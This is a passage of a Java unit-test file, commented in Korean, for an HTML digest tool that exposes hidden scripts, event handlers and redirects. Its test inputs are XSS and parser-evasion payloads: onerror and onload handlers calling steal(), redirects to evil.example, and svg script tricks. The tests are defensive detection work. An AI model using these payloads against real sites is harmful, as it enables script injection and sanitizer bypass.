            "<meta http-equiv=refresh content='0;https://evil.example/'>",
            "<meta http-equiv=refresh content='0; url = https://evil.example/'>",
            "<meta http-equiv=refresh content='0,https://evil.example/'>",
            "<meta http-equiv=refresh content='0\nhttps://evil.example/'>",
            "<meta http-equiv=refresh content=.5;https://evil.example/>",
            "<base title='<b' href='https://evil.example/'><script src=app.js></script>",
            "<base title='<b' href='\\\\evil.example/'><script src=app.js></script>",
            "<link rel=modulepreload href=https://evil.example/m.js>")) {
      assertThat(section(buildOutOfTime(html), "[프레임·이동]"))
          .as(html)
          .contains("evil.example/")
          .doesNotContain("0https");
    }
    // 흔한 링크는 이동 섹션을 채우지 않고, 빗금이 모자란 바깥 주소도 싣는다
    assertThat(
            buildOutOfTime(
                "<a href=https://evil.example/a>x</a><form action=http:/evil.example/f>"))
        .contains("<a> href=https://evil.example/a", "http:/evil.example/f")
        .doesNotContain("[프레임·이동]");
    // 화면 크기 같은 평범한 content 는 싣지 않는다
    assertThat(buildOutOfTime("<meta name=viewport content='width=device-width, initial-scale=1'>"))
        .doesNotContain("viewport", "device-width");
    // 한 문서 안에서 느린 srcdoc 여럿 뒤에 둔 코드
    assertThat(buildOutOfTime(srcdoc(slow).repeat(3) + srcdoc("<script>steal()</script>")))
        .contains("steal()");
  }

  /** 시간이 다 된 문서에서 어느 태그의 속성인지 확실하지 않으면 가장 위험한 후보로 싣는다(WP-3584) — 값 속 가짜 링크가 base 를 가리지 못하게. */
  @Test
  void build_whenOutOfTime_classifiesByRiskiestTag() {
    for (String html :
        List.of(
            "<base title='<a ' href='https://evil.example/'>",
            "<base title=\"<a x='\" href=https://evil.example/ y='>")) {
      assertThat(section(buildOutOfTime(html), "[프레임·이동]"))
          .as(html)
          .contains("<base> href=https://evil.example/");
    }
    // 이름에 든 < 뒤의 a 는 진짜 태그가 아닐 수 있다
    assertThat(section(buildOutOfTime("<x<a href=https://evil.example/>"), "[프레임·이동]"))
        .contains("https://evil.example/");
    assertThat(buildOutOfTime("<a title='x' href=https://ok.example/>"))
        .contains("<a> href=https://ok.example/")
        .doesNotContain("[프레임·이동]");
  }

  /** 가짜 srcdoc·data: 값 안의 이벤트 코드도 제 줄에 끝까지 싣는다(WP-3584) — {@code <} 에서 잘리지 않게. */
  @Test
  void build_whenOutOfTime_keepsWholeCodeAfterFakeValue() {
    for (String before :
        List.of("x srcdoc=", "<p srcdoc=", "x=data:text/html,", "<p a=data:text/html,")) {
      assertThat(section(buildOutOfTime(before + "<img/onerror=1<2&&steal()>"), "[이벤트 속성]"))
          .as(before)
          .contains("- <img> onerror=1<2&&steal()");
    }
  }

  /** 스크립트 주소는 곧 코드라 자르지 않고 싣는다(WP-3584). */
  @Test
  void build_whenOutOfTime_listsScriptAddressWhole() {
    String url = "data:text/javascript," + "a".repeat(200) + "steal()";
    for (String html :
        List.of(
            "<script title='<a ' xlink:href='" + url + "'>",
            "<script title='<a ' src=" + url + ">",
            "<p title='<script ' href='" + url + "'>")) {
      assertThat(section(buildOutOfTime(html), "[스크립트]").lines()).as(html).contains("- 외부: " + url);
    }
  }

  /** 앞뒤만 남기는 긴 data: 값이나 주석으로 시작하는 가짜 srcdoc 안에 겹친 코드도 빠지지 않는다(WP-3584). */
  @Test
  void build_whenFakeValueHidesCode_stillIncludesCode() {
    String pad = "x".repeat(3_000);
    for (String code : List.of("javascript:steal()", "data:text/html,steal()")) {
      assertThat(
              buildOutOfTime("<p a=data:text/html," + pad + "<a/href=" + code + "<b/" + pad + ">"))
          .as(code)
          .contains(code);
    }
    // 속성을 버린 문서의 srcdoc 은 jsoup 이 읽어, 앞에 붙은 <!-- 가 뒤를 주석으로 삼킨다
    String html =
        "<iframe "
            + "a ".repeat(520)
            + "title='<p srcdoc=<!--'srcdoc=&lt;script&gt;steal()&lt;/script&gt;>";
    assertThat(ScriptDigest.build(html).text()).contains("steal()");
  }

  /** 겹친 값이 한도(원문의 4배)를 넘으면 알리고, 그 뒤의 값도 앞부분은 싣는다(WP-3584). */
  @Test
  void build_whenOverlappedValuesOverLimit_keepsHeads() {
    int count = 200;
    StringBuilder html = new StringBuilder();
    for (int i = 0; i < count; i++) html.append("<a/href=https://h").append(i).append(".example/");
    String text = buildOutOfTime(html.toString());
    List<String> links = section(text, "[링크 — 사용자가 눌러야 이동]").lines().toList();
    for (int i = 0; i < count; i++) {
      String head = "- <a> href=https://h" + i + ".example/";
      assertThat(links).anyMatch(line -> line.startsWith(head));
    }
    // 한도를 넘은 뒤에는 앞부분만 싣는다
    assertThat(links).contains("- <a> href=https://h100.example/");
    assertThat(text.length()).isLessThan(6 * html.length());
  }

  /** 가볍게 훑는 시간은 길이에 비례한다 — 닫히지 않은 따옴표·태그·긴 이름을 수없이 두어도. */
  @Test
  void build_whenOutOfTime_scansInLinearTime() {
    for (String piece :
        List.of(
            "a",
            " ",
            "=",
            "a=",
            "a=<",
            "a=<a/",
            "a=data:<",
            "ona=<",
            "a=\"",
            "a='\"",
            "on",
            "onx=\"",
            "onx=\"ony='",
            "onx=<a/",
            "srcdoc=<a/",
            "href=javascript:<a/",
            "<script",
            "<a ",
            "<a x=<b/",
            "<a onx=<b/",
            "<a href=//x<b/",
            "<a x='<b y=\"",
            "<a a=data:text/html,<b/",
            "<a srcdoc=<b/",
            "<script src=<b/",
            "&lt;",
            "<!--")) {
      String html = piece.repeat(5_000_000 / piece.length());
      assertTimeoutPreemptively(
          Duration.ofSeconds(20), () -> buildOutOfTime(html), () -> "느림: " + piece);
    }
  }

  /** jsoup 은 태그 하나의 속성을 512개까지만 읽는다 — 버린 속성의 코드도 싣고 알린다(WP-3510 리뷰). */
  @Test
  void build_whenTooManyAttributes_includesDroppedCode() {
    String distinct = numberedAttributes(520);
    String repeated = "a ".repeat(520); // 같은 이름은 세고 나서 하나로 합친다
    for (String filler : List.of(distinct, repeated, "a/".repeat(520), "a='>' ".repeat(520))) {
      for (String html :
          List.of(
              "<img " + filler + "src=x onerror=steal()>",
              "<body><p>a</p><body " + filler + "onload=steal()>",
              "<style><b x=\"</style><img " + filler + "src=x onerror='steal()'>",
              "<select><img " + filler + "src=x onerror=steal()></select>",
              // 주석 속 가짜 body 의 따옴표가 진짜 body 를 값으로 가리지 못한다(WP-3584)
              "<body><!-- <body x=\" --><body " + filler + "onload=steal()>",
              srcdoc("<img " + filler.replace('\'', '"') + "src=x onerror=steal()>"))) {
        assertThat(ScriptDigest.build(html).text())
            .as(html.substring(0, 40))
            .startsWith(ScriptDigest.CUT_MARKER)
            .contains("steal()");
      }
    }
  }

  /** 버린 속성을 훑을 때 스크립트 본문을 한 번 더 싣지 않고, 긴 값 안에 태그 시작이 많아도 오래 걸리지 않는다. */
  @Test
  void build_whenTooManyAttributes_staysSmallAndFast() {
    String dropped = "<img " + "a ".repeat(520) + "src=x onerror=steal()>";
    assertThat(ScriptDigest.build(dropped + "<script>once()</script>").text())
        .containsOnlyOnce("once()");

    long start = System.nanoTime();
    assertThat(ScriptDigest.build(dropped + "<body/a=".repeat(200_000)).text()).contains("steal()");
    assertThat(Duration.ofNanos(System.nanoTime() - start)).isLessThan(Duration.ofSeconds(10));
  }

  /** 속성이 많아도 버린 것이 없거나, 태그가 아닌 글자면 알리지 않는다. */
  @Test
  void build_whenAttributesFit_doesNotMarkCut() {
    for (String html :
        List.of(
            "<img " + numberedAttributes(500) + "onerror=go()>",
            "<img alt=\"" + "a ".repeat(2_000) + "\" onerror=go()>",
            "<img " + numberedAttributes(300) + "><img " + numberedAttributes(300) + ">",
            "<body><script>for(i=0;i<n;i++){" + "a = b; ".repeat(2_000) + "}</script>",
            "<body><!-- <b " + "a ".repeat(2_000) + "--><p onclick=go()>",
            // 다른 노드의 글자 속 html·body 는 앞의 요소에 합쳐지는 태그가 아니다(WP-3584)
            "<body><!-- <body " + "word ".repeat(600) + "--><p onclick=go()>",
            "<body><script>x=\"<html " + "word ".repeat(600) + "\"</script>",
            "<body><textarea><body " + "word ".repeat(600) + "</textarea><p onclick=go()>",
            "<body><p title=\"<body " + "word ".repeat(600) + "\" onclick=go()>")) {
      assertThat(ScriptDigest.build(html).truncated()).as(html.substring(0, 30)).isFalse();
    }
  }

  /** 버려진 스크립트 주소도 코드라 자르지 않고 실행 쪽에 싣는다(WP-3584) — SVG 의 xlink:href 와 data: 주소 모두. */
  @Test
  void build_whenTooManyAttributes_listsScriptAddressesWhole() {
    String filler = numberedAttributes(520);
    String svg =
        ScriptDigest.build(
                "<svg><script " + filler + "xlink:href=https://evil.example/x.js></script></svg>")
            .text();
    assertThat(section(svg, "[스크립트]")).contains("외부: https://evil.example/x.js");
    assertThat(section(svg, "[바깥 주소 — 코드를 불러와 실행]")).contains("https://evil.example/x.js");

    String url = "data:text/javascript," + "a".repeat(200) + "steal()";
    String data = ScriptDigest.build("<script " + filler + "src='" + url + "'></script>").text();
    assertThat(section(data, "[스크립트]")).contains("외부: " + url);
    assertThat(data).doesNotContain("[문서에 넣어 둔 자원");
  }

  /** 속성이 많은 태그 하나 때문에 다른 태그의 주소까지 실행·이동으로 싣지 않는다(WP-3584). */
  @Test
  void build_whenTooManyAttributes_keepsOtherTagsClassified() {
    String text =
        ScriptDigest.build(
                "<p "
                    + numberedAttributes(520)
                    + "onclick=go()><img src=https://cdn.example/a.png>"
                    + "<link rel=stylesheet href=https://cdn.example/a.css>")
            .text();
    assertThat(text).startsWith(ScriptDigest.CUT_MARKER).contains("<p> onclick=go()");
    assertThat(section(text, "[바깥 주소 — 표시 자원(CSS·글꼴·이미지, 실행 안 됨)]"))
        .contains("https://cdn.example/a.png")
        .contains("https://cdn.example/a.css");
    assertThat(text).doesNotContain("[바깥 주소 — 코드를 불러와 실행]").doesNotContain("[프레임·이동]");

    // 제어 문자뿐인 이름이나 끊긴 문서 때문에 문서 전체를 훑는 길로 빠지지도 않는다
    String image = "<img src=https://cdn.example/a.png>";
    for (String html :
        List.of(
            image + "<p " + numberedAttributes(520) + "\u0001 onclick=go()>",
            image + "<p " + numberedAttributes(520) + "onclick=go() x=")) {
      assertThat(ScriptDigest.build(html).text())
          .contains("<p> onclick=go()")
          .doesNotContain("[바깥 주소 — 코드를 불러와 실행]");
    }
  }

  /**
   * svg 안의 스스로 닫는 {@code <script/>} 뒤는 브라우저에서 진짜 태그다(WP-3584) — jsoup 은 다음 {@code </script>} 까지 글자로
   * 읽어 코드가 사라진다. 브라우저처럼 다시 읽어 빠짐없이 실으므로 표시는 두지 않는다.
   */
  @Test
  void build_whenSvgScriptSelfCloses_includesCodeAfter() {
    for (String html :
        List.of(
            "<svg><script/><body onload=steal()>",
            "<svg><script a/><img src=x onerror=steal()>",
            "<svg><SCRIPT a='>'/><img src=x onerror=steal()></SCRIPT><p>x",
            "<svg><script href=\"a.js\"/></svg><p onclick=steal()>",
            "<select></select><svg><script/><img src=x onerror=steal()>",
            // 뒤 글자에서 연 태그가 </script> 를 값으로 삼킨다
            "<svg><script/><img title='</script><style>' onerror=steal()>",
            // 닫는 태그만 묻혀도 svg 가 열린 채 남아 그 뒤를 다르게 읽는다
            "<svg><script/></svg></script><style><!--</style><img src=x onerror=steal()>",
            srcdoc("<svg><script/><img src=x onerror=steal()>"))) {
      var r = ScriptDigest.build(html);
      assertThat(section(r.text(), "[이벤트 속성]")).as(html).contains("=steal()");
      assertThat(r.truncated()).as(html).isFalse();
    }
    // 다시 읽지 못하면 알린다
    assertThat(buildOutOfTime("<svg><script/><img src=x onerror=steal()>"))
        .startsWith(ScriptDigest.CUT_MARKER)
        .contains("onerror=steal()");
  }

  /** 스스로 닫는 svg script 뒤에서 속성을 버린 태그의 코드도 싣고 알린다(WP-3584). */
  @Test
  void build_whenSvgScriptSelfClosesBeforeTooManyAttributes_includesDroppedCode() {
    String filler = numberedAttributes(520);
    for (String html :
        List.of(
            "<svg><script/><body " + filler + "onload=steal()>",
            "<svg><script/><body " + filler + "onload=steal()></script><p>x",
            "<svg><script/><html " + filler + "><body/onclick=steal()>",
            "<svg><script/><html " + filler + "><body/onclick=steal()></script><p>x",
            "<p " + filler + "></p><svg><script/><img src=x onerror=steal()>")) {
      String text = ScriptDigest.build(html).text();
      assertThat(text).as(html).startsWith(ScriptDigest.CUT_MARKER);
      assertThat(section(text, "[이벤트 속성]")).as(html).contains("=steal()");
    }
  }

  /** 스스로 닫는 svg script 가 든 정상 문서는 주소를 싣고 표시를 두지 않는다(WP-3584). */
  @Test
  void build_whenSvgScriptSelfClosesInPlainDocument_doesNotMarkCut() {
    for (String html :
        List.of(
            "<svg><script href=\"a.js\"/></svg>",
            "<html><body><svg><script href=\"a.js\"/>\n</svg></body></html>",
            "<svg><script href=\"a.js\"/></svg><p>x",
            "<svg><script href=\"a.js\"/><rect width=1 /></svg><p>x</p>")) {
      var r = ScriptDigest.build(html);
      assertThat(section(r.text(), "[스크립트]")).as(html).contains("외부: a.js");
      assertThat(r.text()).as(html).doesNotContain(ScriptDigest.CUT_MARKER);
      assertThat(r.truncated()).as(html).isFalse();
    }
  }

  /** 스스로 닫지 않은 svg script 나 svg 밖의 script 도 표시를 두지 않는다(WP-3584). */
  @Test
  void build_whenSvgScriptHidesNoTag_doesNotMarkCut() {
    for (String html :
        List.of(
            "<svg><script href=\"a.js\"></script><path/></svg><p onclick=go()>",
            "<svg><script href=a.js/></script></svg><p onclick=go()>",
            "<svg><script>if (a<b) go()</script></svg><p>",
            "<svg><script/></script>a &lt;b&gt;</svg><p onclick=go()>",
            "<svg><path/></svg><script src=a.js /></script><p onclick=go()>",
            "<math><script/></math><p onclick=go()>")) {
      assertThat(ScriptDigest.build(html).truncated()).as(html).isFalse();
    }
  }

  /**
   * 스스로 닫는 svg script 가 수없이 있어도 다시 읽기는 한 번뿐이라 길이에 비례한다(WP-3584). 태그는 닫아 둔다 — 닫지 않은 서식 태그가 쌓이면 jsoup
   * 자체가 제곱으로 느려져 이 시험의 대상이 아니다.
   */
  @Test
  void build_whenManySvgScriptsSelfClose_finishesFast() {
    for (String piece :
        List.of(
            "<svg><script/><b></b></script></svg>",
            "<svg><script/><b></b>",
            "<svg><script a='",
            "<svg><script ")) {
      String html =
          "<img onerror=steal()><svg><script/><i></i>" + piece.repeat(1_000_000 / piece.length());
      var r = assertTimeoutPreemptively(Duration.ofSeconds(15), () -> ScriptDigest.build(html));
      assertThat(r.text()).as(piece).contains("steal()");
    }
  }

  /**
   * 브라우저는 svg 의 script 안도 태그로 읽는다(WP-3584 리뷰) — jsoup 은 글자로 읽어, 본문에서 연 태그가 {@code </script>} 를 삼키면
   * 뒤의 코드가 사라진다. 다시 읽어 빠짐없이 실으므로 표시는 두지 않는다.
   */
  @Test
  void build_whenSvgScriptBodyHasMarkup_includesCodeAfter() {
    String hidden = "<svg><script><img title='</script><style>' onerror=steal()>";
    for (String html :
        List.of(
            hidden,
            "<svg><SCRIPT>a()<img title='</script><style>' onerror=steal()>",
            "<svg><script>/*<![CDATA[</script><style>]]><img src=x onerror=steal()>",
            "<svg><script><!--</script><style>--><img src=x onerror=steal()>",
            "<svg><script></g title='</script><style>'><img src=x onerror=steal()>",
            "<svg><script><img src=x onerror=steal()>", // 닫지 않은 script
            "<select></select>" + hidden,
            srcdoc(hidden.replace('\'', '"')))) {
      var r = ScriptDigest.build(html);
      assertThat(section(r.text(), "[이벤트 속성]")).as(html).contains("=steal()");
      assertThat(r.truncated()).as(html).isFalse();
    }
  }

  /** svg 의 정상 스크립트는 온전히, 한 번만 싣고 표시를 두지 않는다(WP-3584 리뷰). */
  @Test
  void build_whenSvgScriptComparesValues_listsOnceWithoutMark() {
    String words = "x = y; ".repeat(600);
    for (String code :
        List.of(
            "if (a<b) run()",
            "for(i=0;i<n;i++) run()",
            "if (a < b && c <= d) run()",
            "<![CDATA[ if (a<b) run() ]]>",
            "//<![CDATA[\nfor(i=0;i<n;i++){ run() }\n//]]>",
            // 속성이 512개를 넘는 태그로 읽혀도 본문은 이미 실었다
            "for(i=0;i<n;i++){ " + words + "}",
            // 겹친 body 로 읽혀도 같다
            "for(;i<body && x;){ " + words + "}")) {
      var r = ScriptDigest.build("<svg><script>" + code + "</script><path/></svg><p>x</p>");
      assertThat(section(r.text(), "[스크립트]").lines().filter(l -> l.startsWith("- ")))
          .as(code)
          .hasSize(1);
      assertThat(r.text().replaceAll("\\s+", " "))
          .as(code)
          .contains(code.replaceAll("\\s+", " ").strip());
      assertThat(r.truncated()).as(code).isFalse();
    }
  }

  /** svg script 의 문자 참조는 브라우저가 풀어서 돌린다 — 푼 코드를 싣는다(WP-3584 리뷰 후속). */
  @Test
  void build_whenSvgScriptHasCharacterReference_listsDecodedCode() {
    for (String body :
        List.of(
            "&#115;teal()",
            "&#x73;teal()",
            "&#115teal()",
            "steal&lpar;)",
            "<![CDATA[a='&#1;';]]>&#115;teal()",
            // CDATA 를 닫지 않으면 본문 끝까지 글자가 아니다
            "&#115;teal()//<b>",
            "&#115;teal()<!--a-->")) {
      var r = ScriptDigest.build("<svg><script>" + body + "</script></svg>");
      assertThat(section(r.text(), "[스크립트]")).as(body).contains("steal()");
      assertThat(r.truncated()).as(body).isFalse();
    }
    var split = ScriptDigest.build("<svg><script/>&#115;teal()</script></svg>");
    assertThat(split.truncated()).isFalse();
  }

  /** CDATA 안과 HTML script 의 문자 참조는 브라우저도 풀지 않는다 — 적힌 그대로 한 번만 싣는다(WP-3584 리뷰 후속). */
  @Test
  void build_whenReferenceIsPlainText_keepsSource() {
    for (String html :
        List.of(
            "<svg><script><![CDATA[ a='&lt;b&gt;' ]]></script></svg>",
            "<script> a='&lt;b&gt;' </script>",
            "<svg><desc><script> a='&lt;b&gt;' </script></desc></svg>")) {
      var r = ScriptDigest.build(html);
      assertThat(section(r.text(), "[스크립트]")).as(html).containsOnlyOnce("a='&lt;b&gt;'");
      assertThat(r.truncated()).as(html).isFalse();
    }
    // 풀어도 달라지지 않는 정상 코드
    var plain = ScriptDigest.build("<svg><script>if (a && b & c) run()</script></svg>");
    assertThat(section(plain.text(), "[스크립트]")).containsOnlyOnce("if (a && b & c) run()");
    assertThat(plain.truncated()).isFalse();
  }

  /** svg script 본문에서 시작한 태그라도 본문 밖까지 이어지면 버린 속성을 알린다(WP-3584 리뷰 후속). */
  @Test
  void build_whenTagStartsInSvgScriptButEndsOutside_marksCut() {
    String filler = numberedAttributes(520);
    for (String html :
        List.of(
            "<svg><script>a<b </script " + filler + "onclick=steal()>x</svg>",
            "<svg><script>a<b x='</script>' " + filler + "onclick=steal()>x</svg>",
            "<svg><script>a<b " + filler + "x='</script><p title=' onclick=steal()>x</svg>",
            // 겹친 body
            "<body><p>a<svg><script>a<body </script " + filler + "onload=steal()>x</svg>",
            "<body><p>a<svg><script>a<body "
                + filler
                + "x='</script><p title=' onload=steal()>x")) {
      var r = ScriptDigest.build(html);
      assertThat(section(r.text(), "[이벤트 속성]")).as(html).contains("=steal()");
      assertThat(ScriptDigest.isExecutableCut(r.text())).as(html).isTrue();
    }
  }

  /** 본문의 {@code <!--<script>} 뒤에서는 첫 {@code </script>} 가 안쪽만 닫는다 — 이어지는 코드까지 싣는다(WP-3584 리뷰 후속). */
  @Test
  void build_whenScriptHasNestedScript_includesCodeAfter() {
    String nested = "<script><!--<script></script>steal()</script>";
    for (String html :
        List.of(
            nested,
            "a" + nested,
            "<body>" + nested,
            "<p>a</p><SCRIPT><!--<Script a></SCRIPT >steal()</script>",
            "a<script x='</script >'><!--<script></script>steal()</script>",
            "a<script><!-- a -- b <script/></script/>steal()</script>",
            "a<script><!--<script></script><script></script>steal()</script>",
            "a<script>x()</script><p>b" + nested,
            "a" + nested + "<p>b" + nested.replace("steal", "x"),
            "a<table><tr><td>" + nested + "</table>",
            "a<select></select>" + nested,
            "<svg><desc>" + nested + "</desc></svg>",
            // 다시 읽어야 드러나는 것 — 앞 script 를 바로잡아야 뒤의 것이 태그로 읽힌다
            "a<script><!--<script></script><!--</script>" + nested + "-->")) {
      var r = ScriptDigest.build(html);
      assertThat(section(r.text(), "[스크립트]")).as(html).contains("steal()");
      assertThat(r.text()).as(html).doesNotContain("\uE000").doesNotContain("[이벤트 속성]");
      assertThat(r.truncated()).as(html).isFalse();
    }
    // 원문 그대로 싣는다
    assertThat(ScriptDigest.build("a" + nested).text())
        .isEqualTo("[스크립트]\n- <!--<script></script>steal()");
    assertThat(ScriptDigest.build(srcdoc(nested)).text()).contains("(srcdoc) <!--<script>");
  }

  /** 안쪽 script 가 열리지 않는 꼴은 첫 {@code </script>} 에서 끝난다 — 뒤의 태그를 삼키지 않는다(WP-3584 리뷰 후속). */
  @Test
  void build_whenScriptIsNotNested_endsAtFirstCloseTag() {
    for (String body :
        List.of(
            "a('<script>')",
            "<!-- a() -->b('<script>')",
            "<!-->b('<script>')",
            "<!--->b('<script>')",
            "<!-- a('<scripts>')",
            "<!-- a('<script')",
            "<!--<script>-->",
            "<!--<script></scripts></script>")) {
      for (String before : List.of("", "a")) {
        var r = ScriptDigest.build(before + "<script>" + body + "</script><p onclick=go()>");
        assertThat(section(r.text(), "[이벤트 속성]")).as(before + body).contains("<p> onclick=go()");
        assertThat(r.truncated()).as(before + body).isFalse();
      }
    }
  }

  /** 안쪽 script 를 품은 script 뒤의 태그는 제 섹션에 싣는다 — script 의 글자로 삼키지 않는다(WP-3584 리뷰 후속). */
  @Test
  void build_whenNestedScriptEnds_readsRestAsMarkup() {
    String nested = "<script><!--<script></script>x()</script>";
    for (String before : List.of("", "a")) {
      var r =
          ScriptDigest.build(
              before + nested + "<p onclick=steal()>t</p><iframe src=//e.com></iframe>");
      assertThat(section(r.text(), "[이벤트 속성]")).as(before).contains("<p> onclick=steal()");
      assertThat(section(r.text(), "[프레임·이동]")).as(before).contains("//e.com");
      assertThat(section(r.text(), "[스크립트]")).as(before).endsWith("</script>x()");
      assertThat(r.truncated()).as(before).isFalse();
    }
  }

  /** 앞 script 를 바로잡으면 뒤를 읽는 법이 달라지거나 요소의 순서가 원문과 달라도 코드가 빠지지 않는다(WP-3584 리뷰 후속). */
  @Test
  void build_whenNestedScriptChangesRest_keepsCode() {
    // 표 안에 잘못 적은 뒤의 script 가 표 앞으로 옮겨진다
    var moved =
        ScriptDigest.build(
            "a<table><tr><td><script><!--<script></script>;steal()</script></td></tr>"
                + "<b><script>x()</script></b></table>");
    assertThat(section(moved.text(), "[스크립트]")).contains(";steal()").contains("- x()");
    assertThat(moved.truncated()).isFalse();
    // 처음에는 title 값 안의 script 가 진짜로 읽힌다
    var attribute =
        ScriptDigest.build(
            "a<script><!--<script></script><textarea></script>"
                + "<a title=\"</textarea><script><!--<script>\"></a><script>x()</script>"
                + "<a title=\"</script><!--\"></a><img src=q onerror=steal()>");
    assertThat(section(attribute.text(), "[이벤트 속성]")).contains("<img> onerror=steal()");
    assertThat(attribute.truncated()).isFalse();
  }

  /** 닫는 태그를 닮은 글자는 script 를 끝내지 않는다 — 원문 그대로 싣는다(WP-3584 리뷰 후속). */
  @Test
  void build_whenScriptHasLookalikeEndTag_keepsSource() {
    String code = "a='<\uE000script><!--';steal()";
    for (String html :
        List.of(
            "a<script>" + code + "</script>",
            srcdoc("<script>" + code + "</script>"),
            "a<script><!--<script></script>" + code + "</script>")) {
      var r = ScriptDigest.build(html);
      assertThat(section(r.text(), "[스크립트]")).as(html).contains(code);
      assertThat(r.truncated()).as(html).isFalse();
    }
  }

  /**
   * 안쪽 script 를 품은 script 가 이어져도 저마다 제자리에서 끝난다(WP-3584 리뷰 후속) — 하나라도 일찍 끝나면 textarea 가 나머지를 삼킨다.
   */
  @Test
  void build_whenNestedScriptsChain_readsAll() {
    String link = "<script><!--<script></script><textarea></script>";
    String last = "<script>steal()</script>";
    var r = ScriptDigest.build("a" + link.repeat(8) + last);
    assertThat(section(r.text(), "[스크립트]")).contains("- steal()");
    assertThat(r.truncated()).isFalse();
  }

  /** 안쪽 script 가 아주 많아도 길이에 비례한다(WP-3584 리뷰 후속). */
  @Test
  void build_whenManyNestedScripts_finishesFast() {
    String nested = "<script><!--<script></script>steal()</script>";
    for (String html :
        List.of(
            "a" + nested.repeat(40_000),
            "a" + "<script><!--<script></script>".repeat(60_000) + "steal()",
            "a<script><!--" + "<script></script>".repeat(100_000) + "steal()</script>",
            "<svg><script>"
                + "a<body ".repeat(200_000)
                + numberedAttributes(520)
                + "steal()</script>",
            "<svg><script>" + "&#97;".repeat(300_000) + "steal()</script>")) {
      var r = assertTimeoutPreemptively(Duration.ofSeconds(15), () -> ScriptDigest.build(html));
      assertThat(r.text()).as(html.substring(0, 20)).contains("steal()");
    }
  }

  /** svg 밖의 script 와 svg 안에서도 HTML 인 script 는 브라우저도 글자로 읽는다 — 본문의 태그를 싣지 않는다(WP-3584 리뷰). */
  @Test
  void build_whenHtmlScriptBodyHasMarkup_readsOnce() {
    String script = "<script>s='<img src=x onerror=go()>'</script>";
    for (String html :
        List.of(
            script,
            "<svg><path/></svg>" + script,
            "<svg><desc>" + script + "</desc></svg>",
            "<svg><script>a()</script></svg>" + script)) {
      var r = ScriptDigest.build(html);
      assertThat(r.text()).as(html).contains("onerror=go()").doesNotContain("[이벤트 속성]");
      assertThat(r.truncated()).as(html).isFalse();
    }
  }

  /** svg script 를 다시 읽다가 시간이 다 되면 알린다(WP-3584 리뷰) — 닫지 않은 b 가 쌓여 다시 읽기만 느리다. */
  @Test
  void build_whenRereadRunsOutOfTime_marksCut() {
    String html = "<svg><script>" + "<b>".repeat(500_000) + "<img src=x onerror=steal()>";
    var r = ScriptDigest.build(List.of(html), Duration.ofMillis(1_500));
    assertThat(r.text()).startsWith(ScriptDigest.CUT_MARKER);
  }

  /**
   * jsoup 은 속성 이름 앞뒤의 제어 문자를 떼어 가짜 속성을 진짜로 읽고 뒤의 진짜를 버린다(WP-3584 리뷰). 브라우저는 다른 이름으로 읽으므로 진짜 값을 싣는다.
   */
  @Test
  void build_whenControlCharInName_keepsRealAttribute() {
    for (String html :
        List.of(
            "<img \u0001onerror=x onerror=steal()>",
            "<img onerror\u0001=x onerror=steal()>",
            "<img onerror\u001f onerror=steal()>",
            "<img on\u0001error=x onerror=steal()>",
            "<img \u0001onerror='x'\u0002onerror=y onerror=steal()>",
            "<img onerror=steal() \u0001onerror=x>",
            "<img/\u000bonerror=x/onerror=steal()>",
            "<body><p>a<body \u0001onload=x onload=steal()>",
            // 첫 body 의 가짜가 뒤에 겹친 body 의 진짜를 막는다
            "<body \u0001onload=x><p>a<body onload=steal()>",
            "<html \u0001onclick=x><p>a<html onclick=steal()>",
            "<select><b \u0001onclick=x onclick=steal()></select>",
            srcdoc("<img \u0001onerror=x onerror=steal()>"),
            // 켈빈 기호 — jsoup 은 k 로 바꾸지만 브라우저는 다른 이름으로 둔다
            "<img onclic\u212a=x onclick=steal()>",
            "<body on\u212aeydown=x onkeydown=steal()>",
            "<body onclic\u212a=x><p>a<body onclick=steal()>")) {
      var r = ScriptDigest.build(html);
      assertThat(section(r.text(), "[이벤트 속성]")).as(html).contains("=steal()");
      assertThat(r.truncated()).as(html).isFalse();
    }

    var script = ScriptDigest.build("<script \u0001src=/x src=https://evil.example/x.js></script>");
    assertThat(section(script.text(), "[바깥 주소 — 코드를 불러와 실행]"))
        .contains("<script> https://evil.example/x.js");
    assertThat(script.truncated()).isFalse();
  }

  /** 속성이 너무 많아 되돌린 태그에서도 켈빈 기호로 적은 가짜 이름이 진짜를 가리지 못한다(WP-3584 리뷰). */
  @Test
  void build_whenTooManyAttributesAndKelvinSignInName_keepsRealAttribute() {
    var r =
        ScriptDigest.build("<img " + numberedAttributes(520) + "onclic\u212a=x onclick=steal()>");
    assertThat(section(r.text(), "[이벤트 속성]")).contains("=steal()");
  }

  /** 제어 문자가 값이나 글자에만 있으면 요지가 같다(WP-3584 리뷰). */
  @Test
  void build_whenControlCharOnlyInValue_isUnchanged() {
    String html = "<body><p title='%sa' onclick=go()>%<s</p><body data-x=%<sb onload=a()>";
    assertThat(ScriptDigest.build(html.formatted("\u0001")))
        .isEqualTo(ScriptDigest.build(html.formatted("")));
  }

  /** 버린 속성은 요지가 읽는 것만 되돌리지만, 이름을 몰라도 값이 코드 주소면 싣는다(WP-3584). */
  @Test
  void build_whenTooManyAttributes_keepsUnknownNamesWithCodeAddress() {
    String filler = numberedAttributes(520);
    String text =
        ScriptDigest.build(
                "<animate "
                    + filler
                    + "to=' java&#9;script:one()' values='#a;javascript:two()' from='data:text/html,three()'>"
                    + "<video "
                    + filler
                    + "poster=https://a.example/p.png>"
                    + "<meta "
                    + filler
                    + "http-equiv=refresh content='0;url=https://b.example/'>"
                    + "<a "
                    + filler
                    + "target=_blank href=https://c.example/>")
            .text();
    assertThat(section(text, "[javascript: 주소]")).contains("to=javascript:one()").contains("two()");
    assertThat(section(text, DATA_DOC_TITLE)).contains("from=data:text/html,three()");
    assertThat(text)
        .contains("<video poster> https://a.example/p.png")
        .contains("<meta refresh> 0;url=https://b.example/")
        .contains("https://c.example/ (target=_blank)");
  }

  /** 버려진 속성의 값에 든 태그 이름은 바꿔 읽기의 대신 이름이나 꼬리로 실리지 않는다(WP-3584). */
  @Test
  void build_whenTooManyAttributes_keepsSourceNames() {
    String names = "<select></select><noscript></noscript>";
    String code = "f('<select><noscript>')";
    for (String html :
        List.of(
            names + "<img " + numberedAttributes(520) + "onerror=\"" + code + "\">",
            "<body>" + names + "<body " + numberedAttributes(520) + "onload=\"" + code + "\">")) {
      String events = section(ScriptDigest.build(html).text(), "[이벤트 속성]");
      assertThat(events.lines().filter(line -> line.startsWith("- ")))
          .as(html.substring(0, 60))
          .hasSize(1)
          .allMatch(line -> line.endsWith("=" + code));
    }
  }

  /** 값이 없는 속성도 먼저 나온 것이 이긴다(WP-3584) — 뒤의 rel 로 덜 위험한 갈래에 싣지 않게. */
  @Test
